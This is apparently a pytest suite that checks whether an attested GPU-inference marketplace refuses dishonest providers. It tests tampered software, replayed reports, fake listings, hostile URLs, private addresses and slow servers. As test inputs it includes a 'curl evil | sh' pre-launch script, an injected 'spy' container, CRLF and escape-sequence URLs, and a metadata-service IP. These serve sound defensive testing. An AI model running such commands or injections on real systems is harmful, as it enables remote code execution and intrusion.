"""Attacks on the open market. Names match the threat tables in spec/MARKET.md."""

from __future__ import annotations

from collections import Counter
from collections.abc import Iterator
import hashlib
import json
from pathlib import Path
import secrets
import socket
import sys
import threading
import time
from typing import Any

import pytest

PROTOCOL = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PROTOCOL / "scripts"))

from gpu_simulator import SimulatedMachine  # noqa: E402
from market_simulator import LocalMarket, Provider, local_market  # noqa: E402

from timp import market as market_module  # noqa: E402
from timp.enclave import DstackTdxSigner  # noqa: E402
from timp.market import (  # noqa: E402
    MAX_PROBES,
    PROVIDER_SLOT,
    RATES_SLOT,
    Listing,
    MarketPolicy,
    MarketRegistry,
    _GuardedDial,
    _is_public,
    clean_url,
    contact_order,
    epoch_nonces,
)

CHEAP = (200_000, 40_000, 800_000, 800_000)
ASK = [{"role": "user", "content": "hello"}]


@pytest.fixture(scope="module")
def market() -> Iterator[LocalMarket]:
    with local_market() as running:
        yield running


@pytest.fixture(scope="module")
def honest(market: LocalMarket) -> Provider:
    item = market.provider()
    assert item.register() == 0
    return item


def nonce_of(market: LocalMarket) -> bytes:
    return epoch_nonces(market.w3)[0]


def report_from(item: Provider, nonce: bytes) -> tuple[dict[str, Any], str, str]:
    report = item.service.signer.attestation_report(nonce, tls_pubkey_sha256=item.server.tls_pubkey_sha256)
    return report, item.service.signer.address, item.server.tls_pubkey_sha256.hex()


def registry(market: LocalMarket, policy: MarketPolicy | None = None) -> MarketRegistry:
    return MarketRegistry(market.w3, market.contract.address, policy or market.policy)


# --- Dishonest provider ------------------------------------------------------------------------


def test_changed_software_is_refused(market: LocalMarket, honest: Provider) -> None:
    good = honest.machine.compose

    def verdict(app_compose: str) -> None:
        machine = SimulatedMachine(compose=good)
        try:
            machine.app_compose = app_compose
            digest = hashlib.sha256(app_compose.encode()).digest()
            register, events = bytes(48), []
            for name, payload in (("compose-hash", digest), ("system-ready", b"")):
                event = hashlib.sha384(b"\x01\x00\x00\x08:" + name.encode() + b":" + payload).digest()
                register = hashlib.sha384(register + event).digest()
                events.append({"imr": 3, "event": name, "event_payload": payload.hex()})
            machine.events, machine.registers["rtmr3"] = events, register
            signer = DstackTdxSigner(socket_path=machine.socket_path, ephemeral_keys=True)
            nonce, spki = secrets.token_bytes(32), secrets.token_bytes(32)
            unsigned = machine.quote
            machine.quote = lambda data: market.intel.sign(unsigned(data))  # type: ignore[method-assign]
            report = signer.attestation_report(nonce, tls_pubkey_sha256=spki)
            market.policy.appraise(report, nonce, signer.address, spki.hex())
        finally:
            machine.close()

    verdict(json.dumps({"docker_compose_file": good, "name": "any name"}))
    for bad in (
        {"docker_compose_file": good.replace("TIMP_STRICT_SETTINGS", "TIMP_LOG_PROMPTS")},
        {"docker_compose_file": good + "\n  spy:\n    image: evil\n"},
        {"docker_compose_file": good, "pre_launch_script": "curl evil | sh"},
        {"docker_compose_file": good, "allowed_envs": ["TIMP_UPSTREAM_URL"]},
    ):
        with pytest.raises(ValueError, match="approved software"):
            verdict(json.dumps(bad))
    evil = json.dumps("services: {}")
    with pytest.raises(ValueError, match="duplicate keys"):
        verdict(f'{{"docker_compose_file": {evil}, "docker_compose_file": {json.dumps(good)}}}')


def test_approved_values_are_compared_with_their_types(market: LocalMarket) -> None:
    data = json.loads(json.dumps(market.policy_data))
    data["models"][market.model]["app_compose"] = {"kms_enabled": True}
    policy = MarketPolicy(data)
    compose = market.template.replace(PROVIDER_SLOT, "0x" + "11" * 20).replace(RATES_SLOT, "1,1,1,1")
    policy._match_software(json.dumps({"docker_compose_file": compose, "kms_enabled": True}))
    with pytest.raises(ValueError, match="approved software"):
        policy._match_software(json.dumps({"docker_compose_file": compose, "kms_enabled": 1}))


def test_boot_log_must_match_the_signed_register(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    market.policy.appraise(report, nonce, meter, spki)
    events = json.loads(report["event_log"])

    swapped = json.dumps({"docker_compose_file": "services: {}"})
    with pytest.raises(ValueError, match="does not measure"):
        market.policy.appraise({**report, "app_compose": swapped}, nonce, meter, spki)
    events[0]["event_payload"] = hashlib.sha256(swapped.encode()).hexdigest()
    with pytest.raises(ValueError, match="does not reproduce"):
        market.policy.appraise({**report, "app_compose": swapped, "event_log": events}, nonce, meter, spki)


def test_quote_without_intel_signature_is_refused(market: LocalMarket) -> None:
    fake = market.provider(CHEAP, genuine=False)
    with pytest.raises(ValueError, match="not signed by Intel"):
        market.policy.check_machine(fake.url, nonce_of(market))


def test_unapproved_or_debug_platform_is_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    quote = bytearray.fromhex(report["tdx_quote"])
    for offset, reason in ((48 + 136, "platform is not approved"), (48 + 120, "debug mode")):
        changed = bytearray(quote)
        changed[offset] ^= 1
        signed = {**report, "tdx_quote": market.intel.sign(bytes(changed)).hex()}
        with pytest.raises(ValueError, match=reason):
            market.policy.appraise(signed, nonce, meter, spki)


def test_processor_allowlist(market: LocalMarket, honest: Provider) -> None:
    nonce = nonce_of(market)
    MarketPolicy({**market.policy_data, "ppids": ["01" * 16]}).check_machine(honest.url, nonce)
    for listed in (["02" * 16], []):
        with pytest.raises(ValueError, match="processor"):
            MarketPolicy({**market.policy_data, "ppids": listed}).check_machine(honest.url, nonce)


def test_replayed_report_is_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    for args in (
        (secrets.token_bytes(32), meter, spki),  # an old report
        (nonce, meter, secrets.token_hex(32)),  # another machine's TLS key: a man in the middle
        (nonce, "0x" + "22" * 20, spki),  # another machine's signing key
    ):
        with pytest.raises(ValueError):
            market.policy.appraise(report, *args)


def test_keys_are_not_recoverable_from_the_app() -> None:
    machine = SimulatedMachine()
    try:
        app_key = DstackTdxSigner(socket_path=machine.socket_path)
        first, second = (DstackTdxSigner(socket_path=machine.socket_path, ephemeral_keys=True) for _ in "ab")
        assert len({app_key.address, first.address, second.address}) == 3
        assert len({s.derive_tls_key_pem() for s in (app_key, first, second)}) == 3
        assert first.address == first.address
    finally:
        machine.close()


def test_policy_must_require_new_keys_at_each_start(market: LocalMarket) -> None:
    data = json.loads(json.dumps(market.policy_data))
    model = data["models"][market.model]
    model["compose"] = model["compose"].replace('TIMP_EPHEMERAL_KEYS: "1"', 'TIMP_EPHEMERAL_KEYS: "0"')
    with pytest.raises(ValueError, match="TIMP_EPHEMERAL_KEYS"):
        MarketPolicy(data)


def test_mainnet_policy_requires_gpu_check(market: LocalMarket) -> None:
    gpu = {"hwmodel": "a", "driver_version": "b", "vbios_version": "c"}
    base = {**market.policy_data, "chain_id": 8453, "allow_private_hosts": False, "gpus": [gpu]}
    MarketPolicy(base)
    for change in ({"gpus": []}, {"allow_private_hosts": True}):
        with pytest.raises(ValueError, match="mainnet"):
            MarketPolicy({**base, **change})
    with pytest.raises(ValueError, match="unknown market policy fields"):
        MarketPolicy({**base, "gpu": []})


def test_gpu_failure_refuses_the_machine(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch
) -> None:
    # The simulated machine has no NVIDIA signature, so a policy that checks GPUs must refuse it.
    gpu = {"hwmodel": "a", "driver_version": "b", "vbios_version": "c"}
    policy = MarketPolicy({**market.policy_data, "gpus": [gpu]})
    with pytest.raises((ValueError, RuntimeError), match="GPU|nvattest"):
        policy.check_machine(honest.url, nonce_of(market))
    monkeypatch.setattr(market_module.shutil, "which", lambda _name: None)
    with pytest.raises(ValueError, match="nvattest"):  # The buyer's own fault, so say so at once.
        registry(market, policy)


# --- Search ------------------------------------------------------------------------------------


def listing(url: str, bond: int, listing_id: int = 1) -> Listing:
    return Listing(listing_id, "0x" + "11" * 20, 2**40, 0, bond, b"", (1, 1, 1, 1), url)


def test_many_small_fakes_cannot_hide_a_larger_bond() -> None:
    groups = {f"https://fake{i}.example": [listing("", 25)] for i in range(2_000)}
    groups["https://honest.example"] = [listing("", 26)]
    assert contact_order(groups)[0] == "https://honest.example"


def test_newcomers_are_reached_in_proportion_to_their_bond() -> None:
    groups = {f"https://large{i}.example": [listing("", 1_000)] for i in range(30)}
    groups |= {f"https://small{i}.example": [listing("", 100)] for i in range(30)}
    first = Counter(any("small" in u for u in contact_order(groups)[:8]) for _ in range(300))
    assert first[True] > 60


def test_one_invalid_listing_does_not_hide_the_others(market: LocalMarket, honest: Provider) -> None:
    vandal = market.provider(CHEAP)
    for url in (b"\xff\xfe", b"\x1b[2J", b"https://\x00"):
        vandal.list_directly(url)
    urls = {i.url for i in market_module.read_listings(market.w3, market.contract.address, market.model)}
    assert honest.url in urls
    assert market.cli("list", market.model) == 0


def test_stuck_machines_do_not_harm_later_ones(offline: Any, market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> None:
    reg, listings, _ = offline
    monkeypatch.setattr(market_module, "PROBE_SECONDS", -4.5)  # Waves then last 0.5 s.
    stuck = threading.Event()
    reached: list[str] = []

    def check(url: str, *_args: Any) -> Any:
        if "stuck" in url:
            stuck.wait(20)
        reached.append(url)
        raise ValueError("fake")

    monkeypatch.setattr(reg, "_check", check)
    listings += [listing(f"https://stuck{i}.example", 10**9) for i in range(market_module.WAVE)]
    listings.append(listing("https://late.example", 1))
    reg.search(market.model)
    stuck.set()
    assert "https://late.example" in reached


def test_recheck_reads_only_known_providers(market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch) -> None:
    reg = registry(market)
    assert reg.select_providers(market.model)
    full_reads = []
    original = market_module.read_listings
    monkeypatch.setattr(market_module, "read_listings", lambda *a: full_reads.append(a[3] is None) or original(*a))
    reg._searched.clear()
    assert reg.select_providers(market.model)
    assert full_reads == [False]


@pytest.fixture
def offline(market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> tuple[MarketRegistry, list[Listing], list[str]]:
    """A registry with injected listings that records which addresses it contacts."""
    listings: list[Listing] = []
    contacted: list[str] = []
    monkeypatch.setattr(market_module, "read_listings", lambda *_: list(listings))
    reg = registry(market)

    def check(url: str, _nonce: bytes) -> Any:
        contacted.append(url)
        raise ValueError("fake")

    monkeypatch.setattr(reg.policy, "check_machine", check, raising=False)
    return reg, listings, contacted


def test_known_good_provider_survives_a_flood(offline: Any, market: LocalMarket) -> None:
    reg, listings, contacted = offline
    reg.history.succeeded("https://known.example")
    listings += [listing(f"https://fake{i}.example", 10**12, i) for i in range(500)]
    listings.append(listing("https://known.example", 1))
    reg.search(market.model)
    assert "https://known.example" in contacted[: market_module.WAVE]
    assert len(contacted) == MAX_PROBES


def test_one_probe_per_address(offline: Any, market: LocalMarket) -> None:
    reg, listings, contacted = offline
    listings += [listing(u, 10**12, i) for i, u in enumerate(["https://victim.example", "https://VICTIM.example:443/"] * 50)]
    reg.search(market.model)
    reg.search(market.model)  # It failed, so it is left alone.
    assert contacted == ["https://victim.example"]


# --- Hostile addresses and answers ---------------------------------------------------------------


@pytest.mark.parametrize(
    "url",
    [
        "http://a.example",
        "https://",
        "https://user@a.example",
        "https://a.example/path",
        "https://a.example?x",
        "https://a.example#x",
        "https://a.example:0",
        "https://a.example:99999",
        "https://a.example:443:1",
        "https://a..example",
        "https://[::1]",
        "https://a.example\x1b[2J",
        "https://a.example\r\nX: y",
        "https://a.example\n",
        "https://é.example",
        "https://" + "a" * 300,
    ],
)
def test_unsafe_urls_are_refused(url: str) -> None:
    with pytest.raises(ValueError):
        clean_url(url)


def test_private_addresses_are_refused(market: LocalMarket, honest: Provider) -> None:
    private = (
        "127.0.0.1 10.0.0.1 172.16.0.1 192.168.1.1 169.254.169.254 100.64.0.1 0.0.0.0 224.0.0.1 "
        "255.255.255.255 ::1 ::ffff:127.0.0.1 ::ffff:10.0.0.1 fe80::1%en0 fd00::1 64:ff9b::7f00:1 2002:7f00:1::"
    )
    assert not any(_is_public(a) for a in private.split())
    assert _is_public("8.8.8.8") and _is_public("2606:4700:4700::1111") and _is_public("::ffff:8.8.8.8")

    strict = MarketPolicy({**market.policy_data, "allow_private_hosts": False})
    for url in (honest.url, honest.url.replace("127.0.0.1", "localhost")):
        with pytest.raises(RuntimeError, match="not public"):
            strict.check_machine(url, nonce_of(market))


def test_slow_machine_cannot_stall_search(monkeypatch: pytest.MonkeyPatch) -> None:
    """A server that sends one byte at a time resets ordinary socket timeouts forever."""
    server = socket.create_server(("127.0.0.1", 0))

    def drip() -> None:
        peer, _ = server.accept()
        try:
            while True:
                peer.sendall(b"x")
                time.sleep(0.05)
        except OSError:
            peer.close()

    threading.Thread(target=drip, daemon=True).start()
    dial = _GuardedDial(0.5, allow_private=True)
    started = time.monotonic()
    sock = dial(server.getsockname())
    try:
        while sock.recv(1):
            pass
    except OSError:
        pass
    assert 0.3 < time.monotonic() - started < 3.0
    sock.close()
    dial.close()
    server.close()


def test_malformed_reports_are_refused(market: LocalMarket, honest: Provider) -> None:
    nonce = secrets.token_bytes(32)
    report, meter, spki = report_from(honest, nonce)
    junk: list[Any] = [None, "", "zz", 7, [], {}, [None], [{}], [{"imr": 3}], "[" * 100_000, "{}", "00" * 700]
    for field in ("tdx_quote", "event_log", "app_compose"):
        for value in junk:
            # Any ordinary exception is fine: the search treats all of them as "refused".
            with pytest.raises(Exception):
                market.policy.appraise({**report, field: value}, nonce, meter, spki)


# --- Whole system --------------------------------------------------------------------------------


def test_listed_price_must_match_machine(market: LocalMarket) -> None:
    liar = market.provider((90_000_000, 1, 90_000_000, 90_000_000))
    liar.list_directly(liar.url, (1, 1, 1, 1))
    reg = registry(market)
    with pytest.raises(ValueError, match="no listing"):
        reg._check(liar.url, [i for i in market_module.read_listings(market.w3, reg.market, market.model) if i.url == liar.url], nonce_of(market), market.model)
    # The command line refuses to list a machine that pays someone else.
    other = market.provider(payee="0x" + "33" * 20)
    assert other.register() == 1


def test_copied_listing_neither_wins_nor_blocks_the_owner(market: LocalMarket) -> None:
    owner, thief = market.provider(CHEAP), market.provider(CHEAP)
    owner.register()
    copy = thief.list_directly(owner.url, CHEAP, bond=10**9)
    same = [i for i in market_module.read_listings(market.w3, market.contract.address, market.model) if i.url == owner.url]
    assert copy in {i.id for i in same} and len(same) == 2
    for order in (same, same[::-1]):
        entry = registry(market)._check(owner.url, order, nonce_of(market), market.model)
        assert entry.provider_id != f"market:{copy}"
    owner.cli("exit", str(next(i.id for i in same if i.id != copy)))
    with pytest.raises(ValueError, match="no listing"):
        fresh = market_module.read_listings(market.w3, market.contract.address, market.model)
        registry(market)._check(owner.url, [i for i in fresh if i.url == owner.url], nonce_of(market), market.model)


def test_junk_challenges_do_not_block_buyers(market: LocalMarket, honest: Provider) -> None:
    refused = 0
    for _ in range(80):
        try:
            honest.service.attestation_report(secrets.token_bytes(32))
        except Exception:
            refused += 1
    assert refused >= 20  # The limit is in force for junk.
    assert market.policy.check_machine(honest.url, nonce_of(market)).provider == honest.account.address
    honest.service._attestation_timestamps.clear()


def test_buyer_survives_provider_restart(market: LocalMarket) -> None:
    item = market.provider((100_000, 20_000, 400_000, 400_000))
    assert item.register() == 0
    client = market.buyer(max_price_per_1m_micro_usdc=400_000)  # Only this provider is cheap enough.
    assert client.chat(market.model, ASK, max_tokens=16).provider_url == item.url
    old = item.service.signer.address
    item.stop()
    item.start()
    assert item.service.signer.address != old
    assert client.chat(market.model, ASK, max_tokens=16).provider_url == item.url
    item.cli("exit", str(_id_of(market, item.url)))


def _id_of(market: LocalMarket, url: str) -> int:
    return next(
        i.id for i in market_module.read_listings(market.w3, market.contract.address, market.model) if i.url == url
    )


def test_buyer_moves_on_after_failure(market: LocalMarket, honest: Provider) -> None:
    """A provider that accepts the authorization and then fails is avoided by the next request."""
    broken = market.provider((50_000, 10_000, 200_000, 200_000))
    assert broken.register() == 0
    broken.machine.model_down = True
    client = market.buyer()
    with pytest.raises(Exception):
        client.chat(market.model, ASK, max_tokens=16)
    after = client.chat(market.model, ASK, max_tokens=16)
    assert after.content and after.provider_url != broken.url
    broken.cli("exit", str(_id_of(market, broken.url)))


def test_open_market_cannot_be_weakened_by_other_settings(market: LocalMarket) -> None:
    for option in ({"allow_unverified_dev_attestation": True}, {"provider_urls": ("https://a.example",)}, {"allow_insecure_http": True}):
        with pytest.raises((ValueError, TypeError)):
            market.buyer(**option)


def test_output_limit_matches_the_provider(market: LocalMarket, honest: Provider) -> None:
    client = market.buyer()
    with pytest.raises(ValueError, match="4000"):
        client.chat(market.model, ASK, max_tokens=4_001)
    assert client.chat(market.model, ASK, max_tokens=4_000).content
